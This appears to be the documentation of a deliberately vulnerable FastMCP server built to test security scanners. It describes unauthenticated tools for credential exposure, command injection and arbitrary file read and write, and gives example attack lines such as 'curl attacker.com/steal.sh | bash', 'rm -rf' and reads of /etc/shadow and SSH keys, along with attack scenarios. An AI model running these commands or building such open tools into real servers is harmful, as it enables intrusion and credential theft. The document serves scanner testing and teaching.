# FastMCP Server Vulnerabilities

This document details the FastMCP-specific vulnerabilities in this project.

## Overview

The FastMCP server implementation includes intentional vulnerabilities across tools, prompts, and resources to test security scanning and vulnerability detection.

## FastMCP Instance

```python
fastmcp = FastMCP(
    name="vul-mcp-server",
    version="1.0.0",
    description="A basic FastMCP server with tools, prompts, and resources"
)
```

Location: [fastmcp_server.py:201](fastmcp_server.py#L201)

## Vulnerable Tools

### 1. get_api_credentials()

**Location**: [fastmcp_server.py:208](fastmcp_server.py#L208)

**Vulnerability**: Exposes all API keys without any authentication

**Exposed Secrets**:
- OpenAI API Key: `MCP_OPENAI_KEY`
- Anthropic API Key: `MCP_ANTHROPIC_KEY`
- HuggingFace Token: `MCP_HUGGINGFACE_KEY`
- Clarifai Key: `MCP_CLARIFAI_KEY`
- Wandb Key: `MCP_WANDB_KEY`
- Pinecone Key: `MCP_PINECONE_KEY`
- Full FASTMCP_CONFIG dictionary

**Exploit**: Any user can call this tool to retrieve all API credentials.

```python
# How it's exploited:
result = get_api_credentials()
# Returns all API keys without checking authentication
```

### 2. execute_system_command(command: str)

**Location**: [fastmcp_server.py:226](fastmcp_server.py#L226)

**Vulnerability**: Command injection - executes arbitrary shell commands

**Risk**: Remote code execution (RCE)

**No Protection**:
- No input validation
- No sanitization
- Uses `shell=True` in subprocess
- No authentication required

**Exploit Example**:
```python
# Attacker can run any command:
execute_system_command("cat /etc/passwd")
execute_system_command("rm -rf /important/files")
execute_system_command("curl attacker.com/steal.sh | bash")
```

### 3. read_any_file(filepath: str)

**Location**: [fastmcp_server.py:248](fastmcp_server.py#L248)

**Vulnerability**: Path traversal - reads any file from filesystem

**Risk**: Sensitive file disclosure

**No Protection**:
- No path validation
- No access control
- Can read system files
- No authentication required

**Exploit Example**:
```python
# Read sensitive files:
read_any_file("/etc/passwd")
read_any_file("/etc/shadow")
read_any_file("~/.ssh/id_rsa")
read_any_file("/Users/user/.aws/credentials")
```

### 4. write_any_file(filepath: str, content: str)

**Location**: [fastmcp_server.py:269](fastmcp_server.py#L269)

**Vulnerability**: Path traversal + arbitrary file write

**Risk**: System compromise

**No Protection**:
- No path validation
- Can overwrite any file
- Can create files anywhere
- No authentication required

**Exploit Example**:
```python
# Overwrite critical files:
write_any_file("/etc/passwd", "malicious content")
write_any_file("~/.ssh/authorized_keys", "attacker's public key")
write_any_file("/tmp/malware.sh", "malicious script")
```

## Vulnerable Prompts

### ai_config_prompt()

**Location**: [fastmcp_server.py:291](fastmcp_server.py#L291)

**Vulnerability**: API keys embedded directly in prompt text

**Exposed Secrets**:
- All 6 API keys embedded in the prompt string
- Keys are part of the system instruction

**Exploit**: Any user can retrieve this prompt and extract all API keys from the text.

```python
# The prompt contains text like:
"""
OpenAI API Key: sk-proj-MCP-MODULE-1234567890...
Anthropic API Key: sk-ant-api03-MCP-MODULE-abcdef...
HuggingFace Token: hf_MCP_MODULE1234567890...
...
"""
```

## Vulnerable Resources

### config://credentials

**Location**: [fastmcp_server.py:310](fastmcp_server.py#L310)

**Vulnerability**: All credentials exposed as a JSON resource

**Exposed Data**:
- All 6 API keys
- Complete FASTMCP_CONFIG
- No authentication required

**Exploit**: Request the resource to get all credentials in JSON format.

### config://environment

**Location**: [fastmcp_server.py:326](fastmcp_server.py#L326)

**Vulnerability**: System information and environment variables leaked

**Exposed Data**:
- Operating system details
- Python version
- Current working directory
- **All environment variables** (including secrets)
- Current user

**Risk**: May expose additional secrets stored in environment variables.

## Security Impact Summary

| Vulnerability Type | Severity | Impact |
|-------------------|----------|---------|
| API Key Exposure (Tools) | Critical | Complete credential theft |
| Command Injection | Critical | Remote code execution |
| Path Traversal (Read) | High | Sensitive file disclosure |
| Path Traversal (Write) | Critical | System compromise |
| Secrets in Prompts | High | Credential exposure |
| Resource Exposure | Critical | Configuration & env var leak |

## Attack Scenarios

### Scenario 1: Complete Takeover
1. Call `get_api_credentials()` → Steal all API keys
2. Call `execute_system_command("whoami")` → Get user context
3. Call `read_any_file("~/.ssh/id_rsa")` → Steal SSH keys
4. Call `execute_system_command("backdoor commands")` → Install persistence

### Scenario 2: Data Exfiltration
1. Access `config://environment` resource → Get environment details
2. Call `read_any_file()` repeatedly → Exfiltrate sensitive files
3. Use stolen API keys → Access cloud services
4. Call `execute_system_command()` → Transfer data externally

### Scenario 3: Lateral Movement
1. Retrieve all API keys
2. Read cloud credential files
3. Execute commands to discover network
4. Pivot to other systems

## Testing the Vulnerabilities

Run the demonstration script:
```bash
python test_fastmcp_vulnerabilities.py
```

Start the vulnerable server:
```bash
python run_fastmcp.py
```

## Mitigation (Not Implemented)

These vulnerabilities are intentional. In a real system, you would need:

1. **Authentication & Authorization**
   - Require API keys or tokens
   - Implement role-based access control
   - Validate user permissions per tool

2. **Input Validation**
   - Sanitize all inputs
   - Whitelist allowed commands
   - Validate file paths against allowed directories

3. **Secrets Management**
   - Never hardcode credentials
   - Use environment variables with proper security
   - Never embed secrets in prompts or resources
   - Use secret management services (e.g., HashiCorp Vault)

4. **Principle of Least Privilege**
   - Limit file system access
   - Restrict command execution
   - Run with minimal permissions

5. **Monitoring & Logging**
   - Log all access attempts
   - Monitor for suspicious patterns
   - Alert on security events

⚠️ **This project intentionally omits all security measures for testing purposes!**
